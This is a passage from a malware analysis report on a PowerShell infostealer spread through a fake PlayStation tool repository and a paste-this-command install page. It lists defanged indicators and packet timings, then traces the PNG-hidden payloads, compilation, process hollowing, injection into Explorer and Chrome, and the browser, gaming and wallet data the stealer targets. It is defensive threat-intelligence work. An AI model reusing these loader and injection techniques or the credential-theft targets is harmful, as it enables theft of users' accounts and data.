"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=gpu-process --disable-gpu-sandbox --use-gl=disabled --gpu-vendor-id=5140 --gpu-device-id=140 --gpu-sub-system-id=0 --gpu-revision=0 --gpu-driver-version=10.0.22000.1 --force-high-res-timeticks=disabled --gpu-preferences=SAAAAAAAAADoAAAIAAAAAAAAAAAAAGAAAQAAAAAAAACEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAQAAAAAAAAABAAAAAAAAAACAAAAAAAAAAIAAAAAAAAA --metrics-shmem-handle=5604,i,11388752441802514590,18440797562827555911,262144 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=872 /prefetch:10
"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=utility --utility-sub-type=on_device_model.mojom.OnDeviceModelService --lang=en-US --service-sandbox-type=on_device_model_execution --force-high-res-timeticks=disabled --metrics-shmem-handle=5476,i,6809780308503834677,10198664673038024001,524288 --field-trial-handle=2112,i,1834556596302539977,10049043367909505149,262144 --variations-seed-version=20260911-090036.930000-production --mojo-platform-channel-handle=5616 /prefetch:14
```

### Network

| Indicator | Role |
|---|---|
| `private-installer[.]cc/install-new/` | Install page. Not in any capture |
| `activator-tunnel[.]cc/update/install` | Source of the first-stage command's script. Not in any capture |
| `cdn[.]shell-activation[.]top`, `85[.]137[.]253[.]109:443` | Serves `/update/ps-release`, `/i/release/b3437862b4db180f.png`, `/b/release?r=<8 hex>` |
| `homaglofago[.]info`, `104[.]21[.]43[.]230:443`, `172[.]67[.]186[.]224:443` | Receives `POST /`. The addresses belong to Cloudflare and are shared with other sites |
| User-Agent `aiotziontz` | On every `POST` to `homaglofago[.]info`; also a string in the recovered DLL |
| User-Agent `Mozilla/5.0 (Windows NT 10.0; Win64; x64)` | Set by the script for the PNG request. A common string, weak as an indicator alone |
| `github[.]com/huddaiami-rgb/playstation-vault-indexer` | Distribution repository. Not accessed for this analysis |

Not indicators: `8.8.8.8` (resolver), `c.pki.goog` (certificate revocation list), Google hosts contacted by Chrome in the Windows 11 run, `224.0.0.251` (multicast DNS), Windows telemetry and notification hosts in the local capture.

### Packet correlation

Byte counts are frame bytes per TCP stream. The Windows 10 capture contains TLS keys; the Windows 11 C2 sessions were not decrypted.

| Frames | Endpoint | Bytes | Step |
|---|---|---|---|
| win10 24-31 | DNS for `cdn[.]shell-activation[.]top` | | 2 |
| win10 32-5442 | `85[.]137[.]253[.]109:443` | 1,239,769 received, 38,052 sent | 2, 3, 5 |
| win10 74, 90 | `GET /update/ps-release`, 200 | 9,850-byte body | 2 |
| win10 94, 1463 | `GET /i/release/b3437862b4db180f.png`, 200 | 1,172,105-byte body | 3 |
| win10 1607, 1609 | `GET /b/release?r=d4cfd946`, 200 | empty body | 5 |
| win10 1611-1616 | DNS and TLS start, `homaglofago[.]info` | | 7 |
| win10 1627, 1704 | `POST /`, 200 | 959 sent, 61,843 received | 7 |
| win10 1822, 1934 | `POST /` | 35,370 sent | 8 |
| win10 2407, 2653 | `POST /` | 62,309 sent | 8 |
| win10 3764, 4447 | `POST /` | 1,025,849 sent | 8 |
| win10 4378, 4709 | `POST /` | 863,343 sent | 8 |
| win10 4678, 4707 | `POST /` | 186,372 sent | 8 |
| win10 1613-5819 | four TCP streams to `104[.]21[.]43[.]230:443` | 2,293,202 sent, 146,790 received | 7, 8 |
| win11 6-3658 | `85[.]137[.]253[.]109:443` | 1,239,284 received, 28,371 sent | 2, 3, 5 |
| win11 1371-3904 | three TCP streams to `172[.]67[.]186[.]224:443` | 1,006,347 sent, 104,675 received | 7, 8 |
| local 670-1673 | `85[.]137[.]253[.]109:443` | 1,240,048 received, 5,371 sent | 2, 3 |

### Cross-run consistency

| Item | Windows 10 | Windows 11 |
|---|---|---|
| Process chain | PowerShell, `csc.exe`, `dllhost.exe` (twice), `Explorer.EXE`, `chrome.exe` | Same |
| Program Files paths | `senoritas\uelyuit.txt`, `ModifiableWindowsApps\uostind` | Same |
| C# source hash | `46a262c0...16d6f7` | Same |
| Payload memory region | `0x140000000`-`0x1400CA000` in PIDs 1360, 4196 | Same range in PIDs 2024, 4948 |
| Temporary names | `cnud4lzz`, `RESE0D6.tmp` | `oh2kojw2`, `RES9F87.tmp` |
| `homaglofago[.]info` | `104[.]21[.]43[.]230`, four streams | `172[.]67[.]186[.]224`, three streams |
| Additional activity | None | Google hosts from Chrome; `svchost.exe -k LocalSystemNetworkRestricted -p -s NgcSvc` |

The names and paths that repeat across runs indicate values fixed in the sample; the temporary names are generated by the compiler. The local capture shows the `cdn[.]shell-activation[.]top` session and no connection to `homaglofago[.]info`. The reason is not established.

### Other indicators

Stage files recovered from the evidence. None of the compiled stages was recorded as a file on disk in the sandbox.

| Item | SHA-256 |
|---|---|
| Stage 2 script (`command2`, 9,662 B) | `e468edef9c656608d2cc7feff290cddcc1d02fcf0f12c096ab7977bff41f0d23` |
| Stage 3 script (17,953 B, decoded) | `5bde62d9e4e2b359bffc31aa7b3afd07e44d59d5a313bac5b532eb48d3febe9e` |
| PNG `b3437862b4db180f.png` (1,172,105 B) | `3c6a5b3f5bd2cbaacd8772e675e20061035d51bc247e0044da0dec28420db212` |
| C# source (10,776 B, decoded) | `c36206f4df6cb753289c106b1c538c9723d73a34a59b1790876b0c06a1fb039b` |
| Runner DLL (68,096 B) | `6bdfefb04b9ffbd285ecb2a7ddceb8e1f12da6f5d068562511190ae2e9d65a55` |
| Payload executable (808,960 B) | `74136c07cb4c48ed80bd549e9e09d6d883a50182058a4e2e89202ad1071375dc` |
| Inner DLL as rebuilt for analysis (625,664 B; will not match a memory dump) | `0808ce38e2f6d40d785a375cd3f0627441ff88e6967260be4e8c5f387ec3e0da` |

Other strings: console titles `APPLICATION Setup 20.8.4740.185` and `SETUP FAILED 0x80075B6A`; C# class `CIJGOhWu`; PDB `boavest.pdb`; key seed `70e0ccd5c6b7a9e05a34b8462b24fd890576434256f5630a`. Present in code but not observed: `%TEMP%\dlv<32 hex>.dll` and `%TEMP%\<8 hex>\<8 hex>.exe`.

## Execution flow

### 1. Delivery

Network activity in this window: not captured. The "Download latest" link in the repository leads to `private-installer[.]cc/install-new/`, which asks the reader to pause real-time protection and paste a command into PowerShell.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Install page</div><div class="fig-sub">As displayed by the page</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig01-install-page.png" alt="Web page titled PowerShell Installer with instructions to pause real-time protection in Windows Defender, run the installer, and turn protection on again" width="825" height="482" loading="lazy" /></div></figure>

### 2. Script retrieval

Network activity: yes (win10 frames 24-90). In the sandbox, `powershell.exe -ExecutionPolicy bypass -File ...\command1.ps1` requested `/update/ps-release` and received 9,850 bytes. The script joins two base64 strings, decompresses them with gzip and runs the result.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Stage 2, deobfuscated</div><div class="fig-sub">Variable names replaced and split strings joined</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig02-stage2-deobfuscated.png" alt="PowerShell that concatenates two base64 strings, decodes and decompresses them, and passes the text to Invoke-Expression" width="931" height="276" loading="lazy" /></div></figure>

### 3. Image download and chunk parsing

Network activity: yes (win10 frames 94-1463). The next script suppresses error output, defines a key seed, downloads the PNG over TLS 1.2 and reads its `tEXt` chunks. The `ekwgi` chunk is `{"n":23,"m":2,"fn":"2.exe","npe":1,"rt":"c"}`. The 23 `xk` chunks hold the executable and the 2 `bl` chunks hold the runner DLL.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Output suppression</div><div class="fig-sub">With added comments</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig03-stage3-preferences.png" alt="Four PowerShell preference variables set to SilentlyContinue" width="474" height="98" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Key seed</div><div class="fig-sub">The conditional shows the failure screen only if the seed is empty; the seed is hard-coded</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig04-stage3-key.png" alt="Assignment of a 48-character hexadecimal seed followed by a condition on it" width="619" height="119" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">PNG download</div><div class="fig-sub">The User-Agent is set by the script</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig05-stage3-download.png" alt="PowerShell WebClient downloading a PNG from cdn.shell-activation.top with a Mozilla User-Agent header" width="608" height="131" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Chunk classification</div><div class="fig-sub">Keywords ekwgi, xk and bl</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig06-stage3-chunks.png" alt="PowerShell that sorts PNG text chunk keywords into metadata, xk pieces and bl pieces" width="504" height="206" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Reassembly</div><div class="fig-sub">Two base64 strings</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig07-stage3-join.png" alt="Two loops that join numbered chunks into two strings" width="579" height="145" loading="lazy" /></div></figure>

### 4. C# compilation

Network activity: none between win10 frames 1463 and 1607. The script decompresses C# source and passes it to `Add-Type`. Triage recorded `csc.exe`, then `cvtres.exe`, and the temporary source, response and DLL files listed above.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Embedded C# source</div><div class="fig-sub">Compressed and base64 encoded</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig08-stage3-csharp.png" alt="PowerShell that decodes an embedded string and compiles it with Add-Type" width="1200" height="194" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Class declaration and memory flags</div><div class="fig-sub">C# class CIJGOhWu</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig16-stage5-flags.png" alt="Constants MEM_COMMIT, MEM_RESERVE and PAGE_EXECUTE_READWRITE" width="759" height="94" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Imported functions</div><div class="fig-sub">kernel32 imports and delegates for Run and SetLog</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig17-stage5-imports.png" alt="C# DllImport declarations and two delegate declarations" width="627" height="279" loading="lazy" /></div></figure>

### 5. Decryption, beacon and loader start

Network activity: yes (win10 frames 1607-1609). The class method `X` computes HMAC-SHA256 with the seed as key over the string `fd35b0c9bc8baa77df83931f22ef052b` and XORs the data with the first 16 bytes. The script requests `/b/release?r=<id>` and then calls `Go`, which maps the runner DLL into the PowerShell process and calls its `Run` export with the executable as input.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Decryption method</div><div class="fig-sub">Method X</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig18-stage5-decryptor.png" alt="C# method that base64 decodes input and XORs it with 16 bytes of an HMAC-SHA256 value" width="584" height="195" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Decryption calls</div><div class="fig-sub">Executable and DLL</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig09-stage3-decrypt.png" alt="Two calls to the X method with the seed" width="650" height="76" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Beacon and loader call</div><div class="fig-sub">The beacon precedes the loader call</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig10-stage3-beacon-run.png" alt="PowerShell that requests the release URL and then calls the Go method" width="786" height="133" loading="lazy" /></div></figure>

### 6. Injection into dllhost.exe

Network activity: none observed between the beacon response (win10 frame 1609) and the DNS query at frame 1611. Triage recorded a memory region at `0x1EA660000`-`0x1EA678000` in the PowerShell process, which equals the runner DLL's image base and image size, and PowerShell writing to and setting the thread context of `dllhost.exe`. The region `0x140000000`-`0x1400CA000` in `dllhost.exe` equals the executable's image base and image size.

From the code: `Run` starts a suspended `dllhost.exe`, `msiexec.exe` or `RuntimeBroker.exe` and tries process hollowing, then a manual map with a remote thread, and finally writes the program to `%TEMP%` and starts it. A payload that exits within 2.5 seconds is treated as a failure and started again. Two `dllhost.exe` processes received writes from PowerShell, which is consistent with that retry.

### 7. Payload start, writes into explorer.exe and first request

Network activity: yes (win10 frames 1611-1704). `dllhost.exe` wrote to the memory of `Explorer.EXE`. From the code, the executable decodes an embedded DLL (base32, XOR, decompression) from long runs of lower-case letters and digits, and injects it into Explorer. The first `POST` sent 959 bytes and received 61,843 bytes. The mapping of this request to a particular function is inferred.

### 8. Browser activity and uploads

Network activity: yes (win10 frames 1822-4709). Five further `POST` requests sent 2,173,243 bytes of bodies. `Explorer.EXE` set the thread context of `chrome.exe`, and `elevation_service.exe` started. Triage does not time these process events against the packet capture, so their order relative to each request is not established.

### 9. Simulated installer and failure screen

Network activity: not attributable to this step. After `Go` returns, the script displays a banner, a list of package names with sizes and hashes that are literals in the script, a progress bar with random delays, and a screen titled `SETUP FAILED 0x80075B6A` that asks the reader to turn antivirus off. No installation of the named software appears in the code.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Progress bar function</div><div class="fig-sub">Text progress bar</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig11-stage3-progress-bar.png" alt="PowerShell function that draws a progress bar" width="1041" height="81" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Random delays</div><div class="fig-sub">Delay function</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig12-stage3-sleep.png" alt="PowerShell function that sleeps for a random interval" width="888" height="80" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Banner</div><div class="fig-sub">Window title and banner</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig13-stage3-banner.png" alt="Write-Host lines that draw the word WELCOME" width="744" height="192" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Package list</div><div class="fig-sub">Literal strings in the script</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig14-stage3-package-list.png" alt="Array of package names with sizes and hash prefixes" width="560" height="139" loading="lazy" /></div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Failure screen</div><div class="fig-sub">Displayed at the end and at each error branch</div></div><div class="fig-draw"><img src="/shared/img/ps5-vault-indexer-powershell-stealer/fig15-stage3-failure-screen.png" alt="Write-Host lines for a setup failed message" width="1310" height="139" loading="lazy" /></div></figure>

### Sandbox tags and heuristics reviewed

| Tag or signature | Assessment |
|---|---|
| `execution`, Command and Scripting Interpreter: PowerShell | Supported |
| `spyware`, "Accesses cryptocurrency files/wallets, possible credential harvesting" | The PDF lists no file or process for it. Collection code and the `POST` uploads are consistent with it; access to a specific wallet file is not shown |
| `discovery`, Browser Information Discovery | Attributed in the PDF only through the tag; the Chrome entries nearby are Chrome's own |
| System Time Discovery | No indicator or distinct evidence. Not relied on |
| Badlisted process makes network request | Supported: PowerShell downloads the later stages |
| Suspicious use of SetThreadContext and WriteProcessMemory | Supported for PowerShell to `dllhost.exe`, `dllhost.exe` to `Explorer.EXE`, and `Explorer.EXE` to `chrome.exe`. Writes by `chrome.exe` to `chrome.exe` and `csc.exe` to `cvtres.exe` are normal parent-to-child behaviour |
| Drops file in Program Files directory | The evidence is "opened for modification". Creation or content is not shown |
| Modifies registry class; Enumerates system info in registry | By `chrome.exe`. Not attributed to the sample |
| EnumeratesProcesses | Common; includes `chrome.exe` and Explorer entries. Not distinguishing |
| NtCreateUserProcessBlockNonMicrosoftBinary | By `chrome.exe`, its own process mitigation |
| AdjustPrivilegeToken | `SeDebugPrivilege` by PowerShell; the code that enabled it was not identified. Shutdown and page-file privileges by Explorer and Chrome are routine |
| FindShellTrayWindow | The `dllhost.exe` entry matches a `Shell_TrayWnd` lookup in the payload. Chrome and Explorer entries are routine |
| SendNotifyMessage, GetForegroundWindowSpam | By Explorer. Relation to the injected DLL is not established |
| Score 8/10, "Likely malicious" | No family is named |

## Reverse engineering notes

The analysis of the compiled stages is static (Ghidra decompiler output, disassembly and a re-implementation of the string and payload decoders) and was not confirmed in a debugger. Functions other than the runner's two exports have no names in the binaries and are identified by address; the descriptions are added for readability.

### Runner DLL (stage 6)

| Function | Address | What the code does |
|---|---|---|
| `Run` (export) | `0x1ea666800` | Takes one program, or a `DLV2` bundle of 1 to 8 programs processed 800 ms apart |
| `SetLog` (export) | `0x1ea6667b0` | Sets a log file path. Not called in this chain, so no log is written |
| Per-program dispatcher | `0x1ea666350` | Validates the PE headers, calls the injector, then the file fallback |
| Injector | `0x1ea662da0` | Process hollowing, then a manual map with a remote thread, for each host |
| Suspended host creation | `0x1ea6613f0` | `CreateProcessW`, suspended and without a window |
| Remote import resolution | `0x1ea6618b0`, `0x1ea6616e0` | Resolves imports in the host, loading missing DLLs remotely |
| Module list entry | `0x1ea662320` | Adds an entry named `payload.exe` to the host's loaded-module list |
| Remote thread start | `0x1ea661960` | `CreateRemoteThread`, otherwise `NtCreateThreadEx` |
| File fallback | `0x1ea661b90` | Writes `%TEMP%\<8 hex>\<8 hex>.exe` and starts it |

Host names stored in the DLL: `dllhost.exe`, `msiexec.exe` and `RuntimeBroker.exe` for x64 programs; `dllhost.exe` and `msiexec.exe` for x86. The manual-map path also patches `ntdll!RtlPcToFileHeader` in the host. No persistence or network code was seen in the functions reachable from `Run`; the C runtime helpers were not reviewed.

### Loader executable (stage 7)

The loader is built with Rust (inferred), uses flattened control flow and has no network imports. The long runs of lower-case letters and digits that resemble padding are ciphertext. The decoding was reproduced, as follows:

1. A table at `0x140068090` lists 205 ciphertext chunks. Chunks 0 to 2 hold the PE header and chunks 3 to 204 the section data.
2. Base32 with a 32-character alphabet taken from a seeded shuffle of `a-z0-9`; every 59th input character is skipped.
3. XOR with a 64-bit keystream.
4. Decompression (stored, LZSS or a Huffman mode).
5. The `MZ` and `PE` signatures are absent from the output and are restored by hand.

Strings decrypted from the loader include `Shell_TrayWnd`, `NtQueryInformationProcess`, `RtlLeaveCriticalSection`, `CreateToolhelp32Snapshot`, `Thread32First`, `Module32FirstW`, `VirtualAllocEx`, `GetSystemMetrics`, `LoadLibraryA` and `GetProcAddress`. The loader routine is at `0x140001000`.

### Inner DLL strings

512 of 581 referenced string fragments were decrypted; 69 were not. The table quotes decrypted strings. The address column gives the nearest call target before the instruction that refers to the strings, taken from a linear disassembly. The control flow is flattened and Ghidra recovers only fragments of these routines, so the addresses locate the references and do not establish function boundaries. A string or API name shows that the code refers to it, not that the behaviour occurred.

| Area | Strings | Nearest call target |
|---|---|---|
| Chromium data | `Login Data For Account`, `Network\Cookies`, `Web Data`, `Local Storage/leveldb`, `encryption_key`, `dpapi_encryption_key` | `0x180054d05` |
| App-Bound Encryption | `app_bound_encrypted_key`, `aster_app_bound_encrypted_key`, `CreateDesktopA`, `CloseDesktop` | Not established |
| Firefox and Gecko data | `logins.json`, `key4.db`, `places.sqlite`, `cookies.sqlite`, `formhistory.sqlite`, `autofill-profiles.json`, `storage\default` | `0x18003bd52` |
| Browser extensions | `\Local Extension Settings`, `\Extensions`, `manifest.json`, `_locales`, `extensions.webextensions.uuids` | Not established |
| Steam, Discord, Roblox | `Software\Valve\Steam`, `SteamPath`, `ConnectCacheID: `, `dQw4w9WgXcQ:`, `Roblox\LocalStorage`, `.ROBLOSECURITY`, `RobloxCookies.dat` | `0x1800144eb`; `0x1800042f9` for `.ROBLOSECURITY` and `RobloxCookies.dat` |
| Screen capture | `BitBlt`, `GetDIBits`, `CreateCompatibleBitmap`, `SetProcessDPIAware` | `0x180001010` |
| Clipboard | `GetClipboardData`, `SetClipboardData`, `EmptyClipboard`, `ltc1`, `addr1`, `bitcoincash:` | `0x180008c3d` |
| Follow-on execution | `curl.exe`, `-fs -o`, `powershell.exe`, `-ex bypass -File`, `/qn /norestart`, `.msi`, `.bat`, `.cmd`, `.ps1`, `TEMP` | `0x18004457f` |
| Process access and injection | `OpenProcess`, `VirtualAllocEx`, `WriteProcessMemory`, `SetThreadContext`, `ResumeThread`, `ReadProcessMemory`, `CreateFileMappingW`, `QueryDosDeviceW` | Not established |
| Tokens | `OpenProcessToken`, `DuplicateTokenEx`, `CreateProcessWithTokenW` | Not established |
| Host information | `USERNAME`, `RtlGetVersion`, `EnumDisplayDevicesW`, `Keyboard Layout\Preload`, `DisplayName`, `DisplayVersion`, `RSMB` | Not established |
| Virtual machines | `VMwareVMware`, `Virtio`, `VEN_1B36`, `LKVMLKVMLKVM`, `Linux KVM Hv`, `prl hyperv`, `Jailhouse`, `NoirVisor`, `OpenBSDVMM58`, `HAXMHAXMHAXM`, `Compaq FX!32` | Not established |
| HTTP and cryptography | `WinHttpOpen`, `WinHttpConnect`, `WinHttpSendRequest`, `POST`, `BCryptOpenAlgorithmProvider`, `ChainingModeGCM` | `0x180005343` (`WinHttpOpen`) |

Literal strings in the rebuilt DLL: `aiotziontz`, `boavest.pdb`, `C:\Program Files\ModifiableWindowsApps\uostind` and `C:\Program Files (x86)\Dolphin Anty\ualteily.cfg`. The last path was not seen in the sandbox runs and its purpose is not established. The path `C:\Program Files\senoritas\uelyuit.txt` was not found in this DLL.

Not found among the decrypted strings: a domain name, a registry Run key or scheduled-task string, and the name of any cryptocurrency wallet product. The request body encryption and the construction of the `homaglofago[.]info` name were not recovered.

## Detection

- **File:** hashes above; `%TEMP%\dlv<32 hex>.dll`; `%TEMP%\<8 hex>\<8 hex>.exe`; `C:\Program Files\senoritas\uelyuit.txt`; `C:\Program Files\ModifiableWindowsApps\uostind`.
- **Registry:** no persistence key to monitor was observed.
- **Process:** `powershell.exe` starting `csc.exe`; `powershell.exe` writing to or setting the thread context of `dllhost.exe` started without arguments; `dllhost.exe` writing to `explorer.exe`; `explorer.exe` setting the thread context of `chrome.exe`.
- **Memory:** PowerShell script block logs containing `CIJGOhWu`; a module named `payload.exe`; an altered `ntdll!RtlPcToFileHeader`.
- **Network:** the domains and the User-Agent `aiotziontz`; paths `/update/ps-release`, `/update/install`, `/i/release/`, `/b/release?r=`.

## MITRE ATT&CK

"Sandbox" means the technique is in the Triage matrix. "Analyst mapping" means it is not.

| Tactic | Technique | Evidence |
|---|---|---|
| Execution | T1204.004 Malicious Copy and Paste | Analyst mapping. Install page and command |
| Execution | T1059.001 PowerShell | Sandbox. Command lines |
| Defense Evasion | T1027.003 Steganography | Analyst mapping. Programs held in PNG text chunks |
| Defense Evasion | T1027.004 Compile After Delivery | Analyst mapping. `csc.exe` compiles the delivered source |
| Defense Evasion | T1140 Deobfuscate/Decode Files or Information | Analyst mapping. Base64, gzip and XOR decoding |
| Defense Evasion | T1620 Reflective Code Loading | Analyst mapping. Runner DLL mapped inside PowerShell |
| Defense Evasion, Privilege Escalation | T1055.012 Process Hollowing | Analyst mapping. Thread context set in `dllhost.exe`; hollowing code in the runner |
| Defense Evasion, Privilege Escalation | T1055 Process Injection | Analyst mapping. Writes into `Explorer.EXE`; thread context in `chrome.exe` |
| Defense Evasion | T1497.001 System Checks | Analyst mapping, from code only. Virtual-machine vendor strings |
| Credential Access | T1552.001 Credentials In Files | Sandbox |
| Credential Access | T1555.003 Credentials from Web Browsers | Analyst mapping, mainly from code. Browser store strings and Chrome injection |
| Discovery | T1217, T1012, T1082, T1124 | Sandbox. Several entries rest on Chrome behaviour; see the review above |
| Collection | T1005 Data from Local System | Sandbox |
| Collection | T1113 Screen Capture | Analyst mapping, from code only |
| Collection | T1115 Clipboard Data | Analyst mapping, from code only |
| Command and Control | T1071.001 Web Protocols | Analyst mapping. HTTPS requests |
| Exfiltration | T1041 Exfiltration Over C2 Channel | Analyst mapping, inferred from upload sizes; content not decrypted |

Deliberately not tagged: persistence techniques (none observed); T1562.001 Impair Defenses (the page and screen ask the reader to pause protection; no code that does so was found); T1056 Input Capture (no evidence); impact techniques (none observed).

## Confidence and limits

**Observed.** The sandbox process chain, command lines, files and registry events; the Windows 10 requests with their sizes and User-Agent; the memory ranges that match the runner and payload image sizes; the local session to `cdn[.]shell-activation[.]top`; the Regshot changes.

**From the code only.** The retry and drop-to-disk behaviour of the runner; the collection, clipboard, screen capture and follow-on execution features of the inner DLL; the virtual-machine checks.

**Inferred.** That the `POST` bodies carry collected data; the assignment of requests to functions; that the second `dllhost.exe` is a retry.

**Not established.** The content of the requests and responses; the malware family; the operator; whether any follow-on file was run; the purpose of the two Program Files paths; persistence by means not covered by these tools. Not analysed: the Procmon log (`Logfile.PML`, no parser available), the registry hive files, the Triage memory dumps, and the Windows 11 C2 traffic (not decrypted). The install page, `activator-tunnel[.]cc` and the repository were not accessed.

*Sources: Triage PDF 261118-pwejfsb17p; `triage_win10.pcapng`; `triage_win11.pcapng`; `ps5.pcapng`; Regshot comparison; static analysis of the recovered files.*

## References

- Triage report: `hxxps[:]//tria[.]ge/261118-pwejfsb17p`
- Distribution repository (not accessed): `hxxps[:]//github[.]com/huddaiami-rgb/playstation-vault-indexer`
